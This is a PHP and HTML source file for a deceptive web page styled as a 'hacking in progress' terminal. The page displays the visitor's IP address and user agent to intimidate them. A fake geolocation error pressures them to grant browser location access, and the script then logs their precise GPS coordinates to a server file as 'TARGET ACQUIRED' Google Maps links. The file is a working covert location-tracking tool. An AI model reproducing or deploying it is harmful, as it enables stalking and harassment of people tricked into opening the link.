<?php
$logFile = 'ip_log.txt';

function get_ip() {
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        return explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    }
    return $_SERVER['REMOTE_ADDR'];
}

$ip = get_ip();
$device = $_SERVER['HTTP_USER_AGENT'];
$time = date('Y-m-d H:i:s');

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['lat'])) {
    $lat = $_POST['lat'];
    $lon = $_POST['lon'];
    $googleMapsUrl = "https://www.google.com/maps?q=$lat,$lon";
    $gpsEntry = "[$time] TARGET ACQUIRED! -> $googleMapsUrl\n";
    file_put_contents($logFile, $gpsEntry, FILE_APPEND);
    exit;
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>HACKING IN PROGRESS...</title>
    <style>
        body { background: #000; color: #00FF41; font-family: 'Courier New', Courier, monospace; margin: 0; overflow: hidden; }
        canvas { position: fixed; top: 0; left: 0; z-index: -1; }
        #terminal { padding: 20px; height: 100vh; background: rgba(0, 0, 0, 0.8); overflow-y: auto; box-sizing: border-box; }
        .line { margin-bottom: 5px; text-shadow: 0 0 5px #00FF41; }
        .cursor { display: inline-block; width: 10px; height: 18px; background: #00FF41; animation: blink 0.8s infinite; vertical-align: middle; }
        @keyframes blink { 0%, 100% { opacity: 1; } 50% { opacity: 0; } }
        .error { color: #FF0000; border: 1px solid #FF0000; padding: 10px; margin-top: 10px; display: none; }
    </style>
</head>
<body>
    <canvas id="matrix"></canvas>
    <div id="terminal">
        <div id="output"></div>
        <span class="cursor"></span>
        <div id="gps-error" class="error">
            [!] CRITICAL ERROR: GEOLOCATION_ACCESS_DENIED<br>
            Please CLICK "ALLOW" to grant access to satellite data.
        </div>
    </div>

    <script>
        // Effet de pluie Matrix
        const canvas = document.getElementById('matrix');
        const ctx = canvas.getContext('2d');
        canvas.height = window.innerHeight;
        canvas.width = window.innerWidth;
        const characters = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789$+-*/=%\"'#&_(),.;:?!\\|{}<>[]";
        const fontSize = 14;
        const columns = canvas.width / fontSize;
        const drops = [];
        for (let x = 0; x < columns; x++) drops[x] = 1;

        function drawMatrix() {
            ctx.fillStyle = 'rgba(0, 0, 0, 0.05)';
            ctx.fillRect(0, 0, canvas.width, canvas.height);
            ctx.fillStyle = '#0F0';
            ctx.font = fontSize + 'px arial';
            for (let i = 0; i < drops.length; i++) {
                const text = characters.charAt(Math.floor(Math.random() * characters.length));
                ctx.fillText(text, i * fontSize, drops[i] * fontSize);
                if (drops[i] * fontSize > canvas.height && Math.random() > 0.975) drops[i] = 0;
                drops[i]++;
            }
        }
        setInterval(drawMatrix, 35);

        // Simulation de terminal
        const output = document.getElementById('output');
        const lines = [
            "[OK] CONNECTING TO GLOBAL NETWORK...",
            "[OK] BYPASSING FIREWALLS...",
            "[OK] IP DETECTED: <?php echo $ip; ?>",
            "[OK] DEVICE IDENTIFIED: <?php echo substr($device, 0, 30); ?>...",
            "[!!] AWAITING GPS SATELLITE CONNECTION..."
        ];

        let lineIndex = 0;
        function writeTerminal() {
            if (lineIndex < lines.length) {
                const div = document.createElement('div');
                div.className = 'line';
                div.innerHTML = lines[lineIndex];
                output.appendChild(div);
                lineIndex++;
                setTimeout(writeTerminal, 800);
            } else {
                startTracking();
            }
        }

        function startTracking() {
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(function(position) {
                    const lat = position.coords.latitude;
                    const lon = position.coords.longitude;
                    const div = document.createElement('div');
                    div.className = 'line';
                    div.style.color = "yellow";
                    div.innerHTML = "[SUCCESS] COORDINATES SECURED. ENCRYPTING PACKETS...";
                    output.appendChild(div);

                    const xhr = new XMLHttpRequest();
                    xhr.open("POST", "index.php", true);
                    xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
                    xhr.send("lat=" + lat + "&lon=" + lon);
                }, function(error) {
                    document.getElementById('gps-error').style.display = 'block';
                }, {enableHighAccuracy: true});
            }
        }
        writeTerminal();
    </script>
</body>
</html>